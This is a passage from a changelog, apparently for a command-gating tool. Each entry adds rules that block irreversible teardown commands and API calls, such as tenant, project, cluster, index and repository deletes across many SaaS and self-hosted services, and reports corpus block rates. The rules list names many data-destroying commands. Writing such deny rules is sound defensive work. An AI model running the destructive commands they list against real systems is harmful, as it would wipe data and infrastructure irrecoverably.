  form is a generic path shape on arbitrary
  hosts and stays a known gap. Single flow and
  project-member deletes, creates, and reads
  stay allowed, as do single Zap and Zapier
  authentication deletes.
- Corpus: 3343/3343 attacks blocked
  (3 new), 0/3690 benign controls
  blocked (10 new).

## 0.21.410 - 2026-12-27

- DBOS teardown now gates as infra_destroy.
  `dbos-cloud app delete` deletes the hosted
  application and cannot be undone (--dropdb
  also drops its isolated database and all
  application data), `dbos-cloud db destroy`
  destroys a provisioned Postgres instance, and
  local `dbos reset` permanently deletes all
  workflow and step metadata in the system
  database. Single-workflow cancel/resume/fork,
  deploy, migrate, and listing stay allowed.
  Hatchet workflow delete stays a known gap:
  the exact REST terminal path was not verified
  from the official OpenAPI spec this run.
- Corpus: 3340/3340 attacks blocked
  (5 new), 0/3680 benign controls
  blocked (10 new).

## 0.21.409 - 2026-12-27

- FusionAuth tenant and SuperTokens app/tenant
  teardown now gate as infra_destroy. FusionAuth
  tenant delete (DELETE /api/tenant/<id> exact
  terminal, host-agnostic, including ?async=true)
  permanently deletes the tenant plus all its
  users, applications, and groups, and
  application delete gates only with
  ?hardDelete=true. SuperTokens app remove (POST
  /recipe/multitenancy/app/remove) irreversibly
  deletes the app, its tenants, and all user
  data, and tenant remove gates with or without
  the appid-<app> prefix. Soft application
  deletes, single user deletes, user-tenant
  disassociation, creates, and reads stay
  allowed.
- Corpus: 3335/3335 attacks blocked
  (6 new), 0/3670 benign controls
  blocked (10 new).

## 0.21.408 - 2026-12-27

- Astronomer Astro deployment and cluster
  teardown now gates as infra_destroy.
  Deployment delete (DELETE
  /v1/organizations/<org>/deployments/<id>
  exact terminal on api.astronomer.io, plus
  the legacy /platform/v1beta1/ prefix)
  deletes the Deployment and immediately all
  infrastructure assigned to it; cluster
  delete removes the whole cluster. The astro
  deployment delete CLI form gates too,
  including --hard. Workspace deletes, token,
  bundle, and agent deletes, creates, reads,
  and generic-host lookalikes stay allowed.
- Corpus: 3329/3329 attacks blocked
  (7 new), 0/3660 benign controls
  blocked (10 new).

## 0.21.407 - 2026-12-27

- Cloudinary tag and prefix asset teardown
  now gates as infra_destroy. Tag delete
  (DELETE /v1_1/<cloud>/resources/<type>/tags/<tag>
  exact terminal on api.cloudinary.com) deletes
  every asset with that tag, permanently. The
  selector form gates only with an all=true or
  prefix= selector visible in the query or body,
  and the cld admin delete_resources_by_prefix
  CLI form gates too. Explicit public_ids lists,
  single-asset destroys, Uploadcare file deletes,
  imgix purges, and generic-host lookalikes stay
  allowed.
- Corpus: 3322/3322 attacks blocked
  (5 new), 0/3650 benign controls
  blocked (10 new).

## 0.21.406 - 2026-12-27

- Coralogix team and Mezmo pipeline teardown
  now gate as infra_destroy. Coralogix team
  delete (DELETE
  /mgmt/openapi/5/aaa/teams/v2/<id> exact
  terminal on the regional management hosts)
  deletes a whole team. Mezmo pipeline delete
  (DELETE /v3/pipeline/<id> exact terminal on
  api.mezmo.com) removes the whole telemetry
  pipeline and cannot be undone. Scoped
  component, rule, key, role, and user deletes,
  reads, updates, and generic-host lookalikes
  stay allowed.
- Corpus: 3317/3317 attacks blocked
  (4 new), 0/3640 benign controls
  blocked (12 new).

## 0.21.405 - 2026-12-27

- Dynatrace Managed cluster environment
  teardown now gates as infra_destroy.
  Environment delete (DELETE
  /api/cluster/v2/environments/<id> exact
  terminal, host-agnostic for self-hosted
  Managed clusters) removes a whole
  environment. Management-zone, settings
  object, single API/cluster token, and
  user-session deletes, environment reads,
  and lookalikes without the cluster prefix
  stay allowed.
- Corpus: 3313/3313 attacks blocked
  (3 new), 0/3628 benign controls
  blocked (9 new).

## 0.21.404 - 2026-12-27

- Eppo environment teardown now gates as
  infra_destroy. Environment delete (DELETE
  /api/v1/environments/<numeric id> on
  eppo.cloud and api.eppo.cloud) deletes the
  environment and all associated data;
  production environments cannot be deleted
  via the API. Experiment delete, flag,
  audience, and allocation archive,
  environment reads and updates, and
  generic-host lookalikes stay allowed.
- Corpus: 3310/3310 attacks blocked
  (3 new), 0/3619 benign controls
  blocked (7 new).

## 0.21.403 - 2026-12-27

- LaunchDarkly and Prefect Cloud teardown now
  gates as infra_destroy. LaunchDarkly project
  delete (DELETE /api/v2/projects/<key> on
  app.launchdarkly.com) permanently removes
  every environment and flag in the project,
  and environment delete (DELETE
  /api/v2/projects/<key>/environments/<key>)
  removes the whole environment estate.
  Prefect Cloud workspace delete (DELETE
  /api/accounts/<id>/workspaces/<id> on
  api.prefect.cloud) removes all workspace
  data including deployments, flow run
  history, work pools, and automations, and
  account delete (DELETE /api/accounts/<id>)
  removes the account. Single flag, context,
  work-queue, service-account, and member
  deletes, workspace transfer, and reads
  stay allowed.
- Corpus: 3307/3307 attacks blocked
  (5 new), 0/3612 benign controls
  blocked (8 new).

## 0.21.402 - 2026-12-27

- Inngest and Trigger.dev teardown now gates
  as infra_destroy. Inngest environment archive
  (PATCH /v2/envs/<id> with isArchived true on
  api.inngest.com) stops every function in the
  environment triggering, and connect-app delete
  (DELETE /v2/apps/<app>) cancels its runs
  including step.sleep waits and stops workers.
  The CLI forms gate only with --prod, since
  without it they hit the local Dev Server.
  Trigger.dev project delete (DELETE
  /api/v1/projects/<ref> on api.trigger.dev)
  cannot be undone, and branch archive makes a
  preview/dev branch permanently read-only.
  Unarchive, function archive, sync, single
  envvar deletes, rename, and reads stay allowed.
- Corpus: 3302/3302 attacks blocked
  (6 new), 0/3604 benign controls
  blocked (11 new).

## 0.21.401 - 2026-12-27

Vector database teardown behind a proxy ran
ungated. Qdrant collection delete on a generic
host now gates with its documented api-key
header as the signal (the bare path stays
allowed), Weaviate DELETE /v1/schema/<Class>
gates on any host since the singular path with
an uppercase class name is distinctive, the
deprecated Milvus POST /v1/vector/collections/
drop gates beside the v2 form, and Pinecone
data-plane POST /vectors/delete with deleteAll
true gates as a namespace wipe. Single-object
deletes, ids-scoped vector deletes, partition
drops, lowercase schema resources, and reads
stay allowed.

- Corpus: 3296/3296 attacks blocked
  (5 new), 0/3593 benign controls
  blocked (6 new).

## 0.21.400 - 2026-12-27

Algolia fallback-host and CLI teardown and
CockroachDB Cloud cluster delete ran ungated.
Algolia index delete drops the index with all
records, rules, settings, and synonyms and
clear deletes all records, so DELETE
/1/indexes/<name> and POST
/1/indexes/<name>/clear now also gate on the
<appId>-1/2/3.algolianet.com fallback write
hosts, and the CLI forms algolia indices
delete and algolia indices clear gate as well.
CockroachDB Cloud DELETE /api/v1/clusters/<id>
exact terminal now gates on
cockroachlabs.cloud; a deleted cluster and
all of its data cannot be restored.
Single-record and single-database deletes,
search, creates, generic-host lookalikes, and
reads stay allowed.

- Corpus: 3291/3291 attacks blocked
  (7 new), 0/3587 benign controls
  blocked (9 new).

## 0.21.399 - 2026-12-27

Codefresh CI teardown ran ungated. Project
delete tears down the whole project
(pipelines, variables, access) and pipeline
delete removes the CI definition plus build
history, with no trash or undo in the vendor
docs, so DELETE /api/projects/<id> and
DELETE /api/pipelines/<name> exact terminal
now gate on g.codefresh.io, and the CLI
forms codefresh delete project and codefresh
delete pipeline gate as well. Single trigger
and execution-context deletes, generic-host
lookalikes, creates, and reads stay allowed.

- Corpus: 3284/3284 attacks blocked
  (6 new), 0/3578 benign controls
  blocked (9 new).

## 0.21.398 - 2026-12-26

Stytch, Descope, and Frontegg identity
teardown ran ungated. Stytch B2B organization
delete removes the organization and all its
members, so DELETE /v1/b2b/organizations/<id>
exact terminal now gates on api.stytch.com.
Descope project delete is irreversible and
tenant delete cannot be undone, so POST
/v1/mgmt/project/delete and /v1/mgmt/tenant/
delete exact terminal now gate on
api.descope.com. Frontegg tenant delete
removes the account and all its users, so
DELETE /tenants/resources/tenants/v1[/<id>]
exact terminal now gates on the region api
hosts. Test-environment, single member or
user, sub-tenant, and metadata deletes,
creates, and reads stay allowed.

- Corpus: 3278/3278 attacks blocked
  (7 new), 0/3569 benign controls
  blocked (9 new).

## 0.21.397 - 2026-12-26

WorkOS organization teardown ran ungated.
Organization delete permanently removes the
whole tenant, SSO connections, directories,
and memberships included, and cannot be
undone, so DELETE /organizations/<id> exact
terminal now gates on api.workos.com. The
path alone is generic, so other hosts and
the api.workos-test.com test environment
stay allowed, as do single membership
deletes, creates, updates, and reads.

- Corpus: 3271/3271 attacks blocked
  (4 new), 0/3560 benign controls
  blocked (7 new).

## 0.21.396 - 2026-12-26

MLflow and ClearML experiment-tracking
teardown ran ungated. `mlflow gc` permanently
deletes runs and experiments already in the
deleted lifecycle stage, artifacts included,
so the bare form and the --experiment-ids,
--older-than, and --all-workspaces forms now
gate; --run-ids alone stays allowed as scoped
cleanup. Registered-model delete is
irrevocable with all versions and aliases,
so DELETE .../mlflow/registered-models/delete
gates on any host, and ClearML project
delete gates as POST .../projects.delete.
Soft-delete, restore, list, single-version,
tag, and create forms stay allowed.

- Corpus: 3267/3267 attacks blocked
  (7 new), 0/3553 benign controls
  blocked (8 new).

## 0.21.395 - 2026-12-26

Chronosphere chronoctl tenant teardown ran
ungated. Bucket, resource-pool, team, and
service-account deletes tear down tenant
structure, retention and routing, and
access, so `chronoctl <resource> delete
<slug>` now gates for those four resources,
including with a leading --api-token flag.
Scoped config deletes (collections,
dashboards, monitors, rules, integrations),
list, read, create, update, and scaffold
stay allowed.

- Corpus: 3260/3260 attacks blocked
  (5 new), 0/3545 benign controls
  blocked (8 new).

## 0.21.394 - 2026-12-26

Keycloak realm teardown and APISIX forced
deletes ran ungated. Realm delete removes
the whole identity estate (users, clients,
roles, keys) with no trash or undo, so
DELETE .../admin/realms/<realm> exact
terminal now gates on any host, including
the legacy /auth prefix and other relative
path prefixes. APISIX plain upstream and
service deletes are reference-guarded, but
force=true bypasses that check and breaks
every dependent route or service, so only
the force=true form gates. Single user,
client, and group deletes, plain APISIX
deletes, route deletes even with force,
creates, and reads stay allowed. The
kcadm.sh delete realms/<realm> CLI form
was already gated.

- Corpus: 3255/3255 attacks blocked
  (5 new), 0/3537 benign controls
  blocked (8 new).

## 0.21.393 - 2026-12-26

Retool workflow teardown ran ungated. Workflow
delete is permanent, skips Trash, and removes
run history with it, so DELETE /api/v2/
workflows/<id> now gates on retool.com hosts
(org subdomain or api.retool.com). The path
shape alone is generic, so self-hosted
arbitrary hosts stay allowed, as do folder,
user (deactivation only), and group deletes,
trigger deletes, creates, and reads. App and
resource delete paths are not verified from
the official reference, so they are not gated.

- Corpus: 3250/3250 attacks blocked
  (3 new), 0/3529 benign controls
  blocked (8 new).

## 0.21.392 - 2026-12-26

Harbor, JFrog Artifactory, and Sonatype Nexus
repository teardown ran ungated. Repository
delete removes the whole repository with every
artifact in it and no trash or undo, so the
distinctive self-hosted API shapes now gate
host-agnostically: Harbor DELETE /api/v2.0/
projects/<project>/repositories/<repository>
(nested names percent-encoded), Artifactory
DELETE /artifactory/api/repositories/<key>
plus the v2 batch form, and Nexus DELETE
/service/rest/v1/repositories/<name>. Harbor
empty-project delete (412 while repositories
remain), artifact and tag deletes, Artifactory
item deletes, Nexus blob-store, health-check,
and browse-folder deletes, creates, updates,
and reads stay allowed.

- Corpus: 3247/3247 attacks blocked
  (6 new), 0/3521 benign controls
  blocked (13 new).

## 0.21.391 - 2026-12-26

Confluence space and Bitbucket repository
teardown ran ungated. Space delete removes
the whole space with every page (admin-only
trash on Cloud, permanently deleted after 60
days; the v2 API has no space-delete form),
so the distinctive /rest/api/space/<key>
shape now gates host-agnostically, including
the /wiki and api.atlassian.com/ex/confluence
OAuth prefixes. Bitbucket repository delete
is documented irreversible, so the Cloud form
gates on api.bitbucket.org and the Data
Center /rest/api/1.0/projects/<key>/repos/
<slug> shape gates host-agnostically. Page
deletes to trash, space label, permission,
and theme deletes, empty-project deletes,
branch deletes, creates, updates, and reads
stay allowed.

- Corpus: 3241/3241 attacks blocked
  (5 new), 0/3508 benign controls
  blocked (12 new).

## 0.21.390 - 2026-12-26

Jira and Jira Service Management project
teardown ran ungated. JSM projects share the
platform project resource, and Data Center is
self-hosted on any host, so the distinctive
/rest/api/<2|3>/project/<key> shape now gates
host-agnostically, including the
api.atlassian.com/ex/jira/<cloudId> OAuth
prefix: project DELETE (enableUndo=false
skips the recycle bin) and the async POST
.../delete form, which deletes permanently
with no bin at all. Archive and restore,
issue deletes, component deletes, servicedesk
organization deletes, creates, updates, and
reads stay allowed.

- Corpus: 3236/3236 attacks blocked
  (6 new), 0/3496 benign controls
  blocked (11 new).

## 0.21.389 - 2026-12-26

Elastic Fleet teardown ran ungated. Fleet
lives on the Kibana host, so the distinctive
/api/fleet/ shapes now gate host-agnostically
with the optional space prefix: agent-policy
delete (the whole policy container and its
integration configs), bulk unenroll (stops
data collection fleet-wide), output delete
(strands every policy pointing at it), and
bulk enrollment-key delete (revokes many
tokens at once). Single-agent unenroll and
delete, single enrollment-key and
cloud-connector deletes, creates, upgrades,
and reads stay allowed.

- Corpus: 3230/3230 attacks blocked
  (6 new), 0/3485 benign controls
  blocked (10 new).

## 0.21.388 - 2026-12-26

Nomad and Consul cluster teardown ran partly
ungated. Namespace and partition deletes and
recursive kv deletes already gated at the CLI,
but raft peer removal in both tools and every
HTTP form ran clean. Nomad and Consul are
self-hosted on arbitrary hosts and share the
/v1/ API shape, so the exact terminal DELETE
forms now gate host-agnostically: namespace
delete (both), Consul admin partition delete,
raft peer removal with an address or id in the
query, and kv delete only with recurse=true,
which greedily wipes every key under the
prefix. Consul global -namespace and -partition
flags now strip before the subcommand match.
Single-key kv delete, plain job stop, keyring
remove, force-leave, list-peers, reads, and
extra trailing segments stay allowed.

- Corpus: 3224/3224 attacks blocked
  (12 new), 0/3475 benign controls
  blocked (21 new).

## 0.21.387 - 2026-12-26

VictorOps and Kibana teardown ran ungated.
VictorOps team and escalation-policy deletes
remove the whole on-call estate for that team
or policy; the exact terminal DELETE forms
now gate on the fixed API host. Single-user
offboarding, member, contact-method, and
personal-rule deletes stay allowed. Kibana is
self-hosted on arbitrary hosts, so the
distinctive spaces, saved-objects, and
detection-engine shapes are the fingerprint:
space delete (which permanently deletes every
saved object in the space), the saved-objects
and detection-rules bulk-delete forms, and
detection index delete now gate, with an
optional space prefix. Single saved-object,
connector, alerting-rule, and detection-rule
deletes, bulk gets, creates, and reads stay
allowed.

- Corpus: 3212/3212 attacks blocked
  (8 new), 0/3454 benign controls
  blocked (12 new).

## 0.21.386 - 2026-12-26

Camunda workflow teardown ran ungated. Camunda
7 is self-hosted on arbitrary hosts, so the
distinctive /engine-rest/ prefix (optionally
/engine/<name>/ after it) is the fingerprint:
deployment, process-definition (by id or by
key, with or without tenant), and tenant
deletes now gate, as do the batch
process-instance delete forms that wipe
matching instances en masse. With cascade,
definition deletes also remove instances and
history. Single-instance delete, suspend,
reads, and process starts stay allowed.
Camunda 8 resource deletion irreversibly
deletes a deployed definition and drains
running instances, and the batch
process-instances deletion/cancellation forms
mass-delete or mass-kill matching instances;
those exact terminal shapes gate
host-agnostically. Single-instance
deletion/cancellation, creates, and searches
stay allowed.

- Corpus: 3204/3204 attacks blocked
  (11 new), 0/3442 benign controls
  blocked (11 new).

## 0.21.385 - 2026-12-26

Splunk and Sumo Logic teardown ran ungated.
Splunk index delete removes the index and its
data estate: the Cloud ACS exact terminal
DELETE /<stack>/adminconfig/v2/indexes/<name>
form now gates on admin.splunk.com, and the
distinctive Enterprise REST shapes
/servicesNS/<owner>/<app>/data/indexes/<name>
and /services/data/indexes/<name> gate on any
host, since Enterprise is self-hosted. The CLI
forms gate too: splunk remove index, splunk
clean eventdata with or without -index (the
bare form wipes every index on the host), and
acs indexes bulk-delete. Dashboard and view
deletes carry no data estate and stay allowed,
as do reads and SPL pipe-to-delete searches,
which only hide events from search. Sumo Logic
collector delete deregisters the collector
irreversibly and removes its sources, and the
offline form bulk-deletes every collector not
seen alive in the window; both exact terminal
DELETE forms now gate on api.sumologic.com and
the pod API hosts. A single source delete is
scoped ingestion config and stays allowed.

- Corpus: 3193/3193 attacks blocked
  (10 new), 0/3431 benign controls
  blocked (11 new).

## 0.21.384 - 2026-12-26

Infisical and Doppler project teardown ran
ungated over HTTP. Infisical project delete
removes the project and all associated secret
data, and even the soft form hides the estate
and schedules permanent deletion; environment
delete does the same to one environment. The
exact terminal DELETE /api/v1/projects/<id>
and /api/v1/projects/<id>/environments/<id>
forms now gate on us.infisical.com and
eu.infisical.com, with or without hardDelete.
The generic shape stays allowed on other
hosts, so self-hosted Infisical is a known
gap, and legacy workspace and CLI forms stay
ungated until verified from official docs.
Doppler project delete is permanent unless
Enterprise Deletion Recovery was enabled; the
exact terminal DELETE /v3/projects/project
form now gates on api.doppler.com, joining the
CLI form that already gated. Config delete is
routine branch cleanup and stays allowed, as
do reads and creates.

- Corpus: 3183/3183 attacks blocked
  (6 new), 0/3420 benign controls
  blocked (8 new).

## 0.21.383 - 2026-12-26

HCP Terraform workspace force delete ran
ungated. It removes the workspace without
checking managed resources, orphaning live
infrastructure Terraform can no longer track.
The exact terminal DELETE
/api/v2/workspaces/<id> and
/api/v2/organizations/<org>/workspaces/<name>
forms now gate on app.terraform.io and
app.eu.terraform.io. Safe-delete refuses while
resources are managed and stays allowed; a
destroy run is body-shaped (is-destroy on
POST /runs) and stays a known gap. Normal run
creates, scoped variable deletes, and reads
stay allowed.

- Corpus: 3177/3177 attacks blocked
  (5 new), 0/3412 benign controls
  blocked (8 new).

## 0.21.382 - 2026-12-26

Scalr workspace and environment delete ran
ungated. Workspace delete removes the state
estate for its tracked infrastructure, and
environment delete cascades its workspaces.
The CLI forms (delete-workspace and
delete-environment) now gate, along with the
exact terminal DELETE
/api/iacp/v3/workspaces/<id> and
/environments/<id> forms on account
subdomains of scalr.io. A destroy run is
body-shaped (is-destroy on POST /runs) and
stays a known gap; normal run creates,
scoped variable deletes, and reads stay
allowed.

- Corpus: 3172/3172 attacks blocked
  (5 new), 0/3404 benign controls
  blocked (8 new).

## 0.21.381 - 2026-12-26

env0 environment destroy ran ungated. It
tears down the real cloud infrastructure the
environment manages, unlike archive, which
only stops tracking and leaves resources
alone. The CLI forms (environment destroy
and the legacy bare destroy) now gate, along
with the exact terminal POST
/environments/<id>/destroy on the fixed SaaS
API host. Archive, deploy, project archive,
and reads stay allowed.

- Corpus: 3167/3167 attacks blocked
  (5 new), 0/3396 benign controls
  blocked (7 new).

## 0.21.380 - 2026-12-26

OpenTaco (formerly Digger) unit teardown ran
ungated. A unit is the state estate for its
tracked infrastructure, so taco unit
rm/delete/remove now gate, along with DELETE
/v1/units/<id> on opentaco or digger hostname
labels (the shape is generic REST, so other
hosts stay allowed). Unit unlock, lock,
restore, download, and list forms stay
allowed. Atlantis has no estate-delete form;
its lock discard and plan/apply forms stay
allowed and are pinned benign.

- Corpus: 3162/3162 attacks blocked
  (5 new), 0/3389 benign controls
  blocked (8 new).

## 0.21.379 - 2026-12-26

Rundeck teardown ran ungated. Project delete
(API v11+, singular project segment) and bulk
job delete (API v5+) now gate in the exact
terminal versioned API forms, host-agnostically
for self-hosted installs, along with the rd CLI
forms (projects delete, jobs purge, with
--url/--authtoken global flags stripped).
Project delete removes all associated jobs and
node sources. Execution-history wipes, single
job delete, key delete, list, and run forms
stay allowed, as does the generic
/api/1/project/<id> shape below the version
floor.

- Corpus: 3157/3157 attacks blocked
  (6 new), 0/3381 benign controls
  blocked (9 new).

## 0.21.378 - 2026-12-26

AWX and Ansible Automation Platform controller
teardown ran ungated. Organization, inventory,
project, and credential deletes now gate in
both exact terminal API forms (/api/v2/ and
the AAP gateway /api/controller/v2/, numeric
id) and the awx CLI forms, with --conf.* global
flags stripped. Inventory delete permanently
removes every host and group in it, and project
or credential delete breaks every template using
them. Job and workflow template, host, group,
team, user, schedule, and token deletes stay
allowed, as do reads and launch forms. The
Zendesk single-organization shape stays allowed
on its pinned host.

- Corpus: 3151/3151 attacks blocked
  (8 new), 0/3372 benign controls
  blocked (10 new).

## 0.21.377 - 2026-12-26

Chef, Puppet, and SaltStack config-management
teardown ran ungated. Bulk and estate forms
now gate: knife cookbook and node bulk delete,
cookbook delete --all, environment delete, and
chef-server-ctl cleanse. Puppet node purge and
puppetserver ca clean gate, and the PuppetDB
admin command endpoint gates only when a delete
command or purge_nodes operation is visible in
the body. Salt salt-key delete-all and glob
deletes gate. Single named knife deletes, one
exact salt-key delete or reject, list and show
forms, ca list and sign, and agent runs stay
allowed.

- Corpus: 3143/3143 attacks blocked
  (14 new), 0/3362 benign controls
  blocked (15 new).

## 0.21.376 - 2026-12-26

Zabbix and Nagios XI monitoring teardown ran
ungated. Zabbix host.delete, hostgroup.delete,
and template.delete (which cascades to linked
hosts) now gate when the JSON-RPC method is
visible in the body of a POST to
api_jsonrpc.php, the self-hosted fingerprint;
reads and creates share that endpoint, so only
the destructive method gates. Nagios XI host
and service config deletes gate on the
nagiosxi/api/v1/config shape, plus the
on-server nagiosql_delete_host.php script.
Maintenance, item, and trigger deletes,
massremove unlinks, objects reads,
applyconfig, and downtime stay allowed.

- Corpus: 3129/3129 attacks blocked
  (7 new), 0/3347 benign controls
  blocked (10 new).

## 0.21.375 - 2026-12-26

Snowflake and Tableau teardown ran ungated.
Snowflake account, managed-account, and
database deletes now gate on account hosts
(*.snowflakecomputing.com): account and
managed-account delete remove the whole
account estate, and database delete drops
the database and all objects it contains.
Tableau project delete (project plus every
nested workbook and data source) and site
delete (sync and async-delete forms) gate
host-agnostically on the versioned
/api/<version>/sites/ shape, since Tableau
is self-hosted. Warehouse, schema, table,
workbook, data source, and user deletes,
undrop, and reads stay allowed.

- Corpus: 3122/3122 attacks blocked
  (8 new), 0/3337 benign controls
  blocked (10 new).

## 0.21.374 - 2026-12-26

Metabase, Superset, and Redash BI teardown
ran ungated. Distinctive forms now gate on
any host, since all three are self-hosted:
Redash DELETE /api/data_sources/<id> (whole
connection estate), Superset bulk DELETE
/api/v1/dashboard/ and /api/v1/chart/, and
Superset POST /api/v1/(chart|dashboard|dataset)/<id>/purge
(permanent removal of soft-deleted items).
Single database, dashboard, collection,
chart, dataset, query, and dashboard deletes
are generic REST shapes, so they gate only
on metabase/superset/redash hostname-label
hosts. Card, widget, and visualization
deletes, soft archive, restore, and reads
stay allowed.

- Corpus: 3114/3114 attacks blocked
  (11 new), 0/3327 benign controls
  blocked (10 new).

## 0.21.373 - 2026-12-26

Grafana teardown ran ungated. DELETE
/api/dashboards/uid/<uid> and
/api/datasources/uid/<uid> permanently remove
the dashboard or data source, and the newer
/apis/folder.grafana.app/v1/namespaces/<ns>/folders/<uid>
form deletes a folder. Those distinctive
exact terminal forms now gate on any host,
since Grafana is self-hosted. Folder delete
(/api/folders/<uid>, wipes its dashboards and
alerts) and org delete (/api/orgs/<id>, wipes
the whole organization) are generic REST
shapes, so they gate only on Grafana-shaped
hosts (Grafana Cloud suffix or a grafana
hostname label). Alert-rule, annotation, team,
snapshot, and other scoped deletes, plus
reads and dashboard create/update, stay
allowed.

- Corpus: 3103/3103 attacks blocked
  (6 new), 0/3317 benign controls
  blocked (8 new).

## 0.21.372 - 2026-12-26

ConfigCat and DevCycle feature-flag teardown
ran ungated. On api.configcat.com, DELETE
/v1/products/<id> permanently removes the
product with every config, flag, environment,
and segment in it, and DELETE
/v1/environments/<id> permanently removes
every flag value in that environment. On
api.devcycle.com, DELETE /v1/projects/<key>
removes the project with its features,
variables, environments, and audiences, and
DELETE /v1/projects/<project>/environments/<key>
removes all targeting rules so SDKs fall back
to code defaults. The exact terminal forms
now gate. Config, feature, variable, audience,
and other scoped deletes, plus reads, stay
allowed.

- Corpus: 3097/3097 attacks blocked
  (6 new), 0/3309 benign controls
  blocked (8 new).

## 0.21.371 - 2026-12-26

Split.io (Harness FME) environment teardown
ran ungated. On api.split.io, DELETE
/internal/api/v2/environments/ws/<workspaceId>/<environmentId>
permanently removes the environment with
every flag state and targeting definition
in it, so the exact terminal form now
gates. Single-flag delete, one-environment
definition delete, segment delete,
kill/restore, archive, and reads stay
allowed.

- Corpus: 3091/3091 attacks blocked
  (3 new), 0/3301 benign controls
  blocked (6 new).

## 0.21.370 - 2026-12-26

Better Stack and Axiom observability
teardown ran ungated. On
telemetry.betterstack.com, DELETE
/api/v7/sources/<id> deletes a telemetry
source permanently with its stored data
and child applications, and DELETE
/api/v5/collectors/<id> deletes a
collector plus its source and all its
data. On errors.betterstack.com, DELETE
/api/v4/applications/<id> deletes an
error-tracking application permanently
with stored data removed. On
*.betterstackcloud.com, DELETE
/v1/servers/<id> destroys a cloud server.
On api.axiom.co, DELETE /v2/datasets/<id>
and the axiom dataset delete CLI
permanently delete a dataset and all its
data, so the exact terminal forms now
gate. Single monitor and field deletes,
routine Axiom retention trims, and reads
stay allowed. Other Better Stack cloud
kinds stay ungated until their exact
DELETE paths are verified from official
cloud docs.

- Corpus: 3088/3088 attacks blocked
  (10 new), 0/3295 benign controls
  blocked (12 new).

## 0.21.369 - 2026-12-26

Bugsnag and Rollbar error-tracking teardown
ran ungated. On api.bugsnag.com and
api.bugsnag.smartbear.com, with or without
the /2 prefix, DELETE /projects/<id> deletes
the project with all errors and settings,
DELETE /organizations/<id> deletes the org
with all projects, and DELETE
/projects/<id>/errors deletes every error in
the project, so the exact terminal forms now
gate. On api.rollbar.com, DELETE
/api/1/project/<id> permanently deletes the
project with every item and occurrence, so it
gates too. Single error and occurrence
deletes, api_key regeneration, collaborator,
team, saved-search, feature-flag,
access-token, and notification-rule deletes,
item PATCH, and reads stay allowed.

- Corpus: 3078/3078 attacks blocked
  (14 new), 0/3283 benign controls
  blocked (18 new).

## 0.21.368 - 2026-12-26

Rootly incident-management teardown ran
ungated. DELETE /v1/services/<id>,
/v1/schedules/<id> (schedule delete is
permanent), and
/v1/escalation_policies/<id> remove the
service catalog and on-call estate, and
the June 2026 POST bulk_delete endpoints
for services, functionalities,
environments, and teams plus POST
/v1/catalogs/<id>/entities/bulk_delete
wipe up to 100 records per request, so
the exact terminal forms now gate on
api.rootly.com. Single incident and
schedule-rotation-active-day deletes,
bulk_upsert, create, update, and reads
stay allowed. Blameless has no public
documented API, so nothing gates there.

- Corpus: 3064/3064 attacks blocked
  (7 new), 0/3265 benign controls
  blocked (10 new).

## 0.21.367 - 2026-12-26

incident.io catalog and schedule teardown
ran ungated. DELETE /v3/catalog_types/<id>
(and the deprecated v2 form) archives a
catalog type with all its entries, POST
/v3/catalog_entries/actions/bulk_archive
archives up to 250 entries of one type in
one request, and DELETE /v2/schedules/<id>
archives an on-call schedule, with no
unarchive or restore endpoint in the
official API reference, so the exact
terminal forms now gate on api.incident.io.
Single catalog entry archive, escalation
path, incident role, severity, schedule
override and replica deletes, incident
create and edit, schedule create, update
and preview, and reads stay allowed.
FireHydrant incident archive is reversible
and its service and runbook delete paths
are unverified, so nothing gates there.

- Corpus: 3057/3057 attacks blocked
  (5 new), 0/3255 benign controls
  blocked (13 new).

## 0.21.366 - 2026-12-26

SonarQube and SonarCloud project teardown
ran ungated. POST /api/projects/delete
deletes a project with its analysis
history irrecoverably, and POST
/api/projects/bulk_delete wipes up to
1,000 matching projects, so both exact
terminal forms now gate host-agnostically
(SonarQube is self-hosted, with an
optional single web-context segment).
Quality gate and profile deletes, branch
and analysis deletes, create, update_key,
visibility changes, and reads stay
allowed. Codecov has no documented API
delete form, so nothing gates there.

- Corpus: 3052/3052 attacks blocked
  (5 new), 0/3242 benign controls
  blocked (8 new).

## 0.21.365 - 2026-12-26

UptimeRobot, Pingdom, and Checkly check
teardown ran ungated. Monitor and check
delete destroys the alerting object plus
its collected history irreversibly, so
the exact terminal forms now gate on the
pinned API hosts: UptimeRobot DELETE
/v3/monitors/<id>, the legacy form POSTs
/v2/deleteMonitor and /v2/resetMonitor
(stats wipe), and the uptimerobot CLI
monitors delete; Pingdom DELETE
/api/3.1/checks/<id> and bulk DELETE
/api/3.1/checks with the delcheckids
query marker; Checkly DELETE
/v1/checks/<id>. Pause/start, bulk pause,
status-page, check-group, and
alert-channel deletes, reads, and
generic-host shapes stay allowed.

- Corpus: 3047/3047 attacks blocked
  (8 new), 0/3234 benign controls
  blocked (10 new).

## 0.21.364 - 2026-12-26

Honeycomb and New Relic observability
teardown ran ungated. DELETE
/1/datasets/<slug> and DELETE
/2/teams/<team>/environments/<id> on
api.honeycomb.io and api.eu1.honeycomb.io
irreversibly wipe the telemetry estate, so
they now gate, along with the PUT/PATCH
that sets delete_protected false, the
arming move deletion protection requires
first. New Relic DELETE
/v2/alerts_policies/<id>.json on
api.newrelic.com and api.eu.newrelic.com
gates too: policies cannot be disabled, so
delete is the only off switch. The
NerdGraph entityDelete and
agentApplicationDelete mutations gate in
the POST /graphql body on those hosts.
Column, trigger, condition, and synthetics
deletes, dashboard delete (undelete
exists), NRQL queries, protection-on
updates, and reads stay allowed.

- Corpus: 3039/3039 attacks blocked
  (8 new), 0/3224 benign controls
  blocked (10 new).

## 0.21.363 - 2026-12-26

Flagsmith and Unleash feature-flag teardown
ran ungated. flagsmith project, environment
(env), and organisation (org) delete remove
the flag estate, so they now gate, with the
global --api-url flag stripped when it rides
before the subcommand. The HTTP forms gate
too: DELETE /api/v1/projects/<id> and
/api/v1/environments/<key> on
api.flagsmith.com (host-pinned, the project
path shape is generic), and DELETE
/api/admin/projects/<id> and
/api/admin/environments/<name> on any host
(Unleash is self-hosted, the /api/admin/
prefix is the fingerprint). Feature and
segment deletes, environment key delete,
flag override deletes, scoped feature
deletes, and reads stay allowed.

- Corpus: 3031/3031 attacks blocked
  (9 new), 0/3214 benign controls
  blocked (10 new).

## 0.21.362 - 2026-12-26

Argo Workflows teardown ran ungated. argo
cron delete and argo template delete remove
the schedule and definition estate, and bulk
argo delete --all/-A wipes every run in the
namespace, so they now gate, with the
persistent -n/--namespace flag stripped when
it rides before the subcommand. The HTTP
forms gate too: DELETE
/api/v1/cron-workflows/<ns>/<name>,
